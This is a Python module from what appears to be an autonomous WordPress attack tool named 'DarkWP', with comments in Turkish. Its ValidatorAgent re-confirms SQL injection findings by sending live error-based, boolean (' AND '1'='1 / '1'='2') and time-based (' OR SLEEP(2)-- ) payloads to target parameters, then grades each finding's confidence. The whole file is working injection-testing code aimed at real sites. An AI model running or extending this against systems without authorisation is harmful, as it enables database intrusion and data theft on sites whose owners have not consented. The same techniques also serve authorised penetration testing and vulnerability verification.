# agents/tier5.py — DarkWP otonomi: FindingValidator (SQLi yeniden dogrulama)
import sys, re, time
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent


class ValidatorAgent(Agent):
    name = "ValidatorAgent"
    def followup(self, bus, http):
        n = 0
        for f in list(bus.findings):
            if getattr(bus, "stopping", None) and bus.stopping(): break
            cat = (f.get("category") or "").lower()
            if "sql" not in cat: continue
            if f.get("verification"): continue
            url = f.get("url")
            txt = (f.get("detail") or "") + " " + (f.get("evidence") or "")
            m = re.search(r'param[=:]\s*([A-Za-z0-9_\-\[\]]+)', txt)
            param = m.group(1) if m else None
            point = None
            for p in bus.points:
                if p.get("url") == url:
                    if param and param in (p.get("data") or {}): point = p; break
                    if not param and p.get("data"):
                        param = list(p["data"].keys())[0]; point = p; break
            if not point or not param or param not in (point.get("data") or {}): continue
            ev = []
            # 1) error-based tekrarlanabilirlik
            ok_err = 0
            for pl in ("'", "''", "'--"):
                try:
                    r = dw.inject(http, point, param, pl)
                    if r and dw.is_sql_error(r.text or ""): ok_err += 1
                except Exception: pass
            if ok_err >= 1: ev.append("error_based")
            # 2) boolean fark
            try:
                base = str(point["data"].get(param, ""))
                r1 = dw.inject(http, point, param, base + "' AND '1'='1")
                r2 = dw.inject(http, point, param, base + "' AND '1'='2")
                if r1 and r2 and dw.ratio(r1.text or "", r2.text or "") < 0.85:
                    ev.append("boolean_diff")
            except Exception: pass
            # 3) time-based
            try:
                bt = dw.baseline_time(http, bus, point, param)
                t0 = time.time()
                dw.inject(http, point, param, str(point["data"].get(param, "")) + "' OR SLEEP(2)-- ")
                if time.time() - t0 > max(bt + 1.5, 2.0):
                    ev.append("time_based")
            except Exception: pass
            f["verification"] = ev
            if len(ev) >= 2: f["confidence"] = "kesin"
            elif len(ev) == 1 and not f.get("confidence"): f["confidence"] = "olası"
            n += 1
            if n >= 20: break
        if n: bus.log("  [validator] %d SQLi bulgusu yeniden dogrulandi" % n)
